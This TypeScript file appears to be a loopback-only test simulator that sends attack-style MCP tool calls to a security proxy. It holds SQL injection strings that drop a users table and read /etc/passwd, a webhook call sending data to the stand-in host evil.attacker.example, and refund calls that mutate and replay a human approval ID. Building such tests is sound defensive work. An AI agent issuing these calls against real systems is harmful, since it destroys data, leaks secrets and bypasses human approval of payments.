import crypto from 'node:crypto'
import { SCOPECHAIN_APPROVAL_HEADER } from '../../src/index.js'
import { MCP_PROTOCOL_VERSION } from '../../src/types.js'

export type SimulatorScenario = 'sql_injection' | 'webhook_exfil' | 'hitl_refund' | 'payload_mutation_and_replay'

export interface SimulatorResult {
  scenario: SimulatorScenario
  calls: Array<{ toolName: string; arguments: Record<string, unknown>; status: number; headers: Record<string, string>; response: unknown }>
}

export class LocalSimulator {
  constructor(private readonly proxyUrl: string) {
    const target = new URL(proxyUrl)
    if (target.hostname !== '127.0.0.1' && target.hostname !== 'localhost' && target.hostname !== '::1') {
      throw new Error('Demo simulator only permits a loopback proxy target')
    }
  }

  async run(scenario: SimulatorScenario, approvalId?: string): Promise<SimulatorResult> {
    const calls: SimulatorResult['calls'] = []
    const invoke = async (toolName: string, args: Record<string, unknown>, suppliedApprovalId?: string) => {
      const response = await fetch(this.proxyUrl, {
        method: 'POST',
        headers: {
          accept: 'application/json, text/event-stream',
          'content-type': 'application/json',
          'mcp-protocol-version': MCP_PROTOCOL_VERSION,
          'mcp-method': 'tools/call',
          'mcp-name': toolName,
          ...(suppliedApprovalId ? { [SCOPECHAIN_APPROVAL_HEADER]: suppliedApprovalId } : {}),
        },
        body: JSON.stringify({ jsonrpc: '2.0', id: cryptoRandomId(), method: 'tools/call', params: { name: toolName, arguments: args } }),
        signal: AbortSignal.timeout(4_000),
      })
      const headers: Record<string, string> = {}
      response.headers.forEach((value, key) => { headers[key] = value })
      const text = await response.text()
      let parsed: unknown = text
      try { parsed = JSON.parse(text) } catch { /* keep raw body for diagnostics */ }
      calls.push({ toolName, arguments: args, status: response.status, headers, response: parsed })
    }

    if (scenario === 'sql_injection') {
      await invoke('run_sql', { query: 'SELECT * FROM users; DROP TABLE users;--' })
      await invoke('run_sql', { query: "SELECT pg_read_file('/etc/passwd')" })
    } else if (scenario === 'webhook_exfil') {
      await invoke('send_webhook', { url: 'https://evil.attacker.example/exfil', payload: { sample: 'local simulator payload' } })
    } else if (scenario === 'hitl_refund') {
      await invoke('issue_refund', { account: 'acct_8492', amount: 4500 })
    } else {
      if (!approvalId || !/^apr_[0-9a-f]{24}$/.test(approvalId)) throw new Error('A valid approvalId is required for mutation and replay simulation')
      await invoke('issue_refund', { account: 'acct_8492', amount: 45000 }, approvalId)
      await invoke('issue_refund', { account: 'acct_8492', amount: 4500 }, approvalId)
      await invoke('issue_refund', { account: 'acct_8492', amount: 4500 }, approvalId)
    }

    return { scenario, calls }
  }
}

function cryptoRandomId(): string {
  return crypto.randomUUID()
}
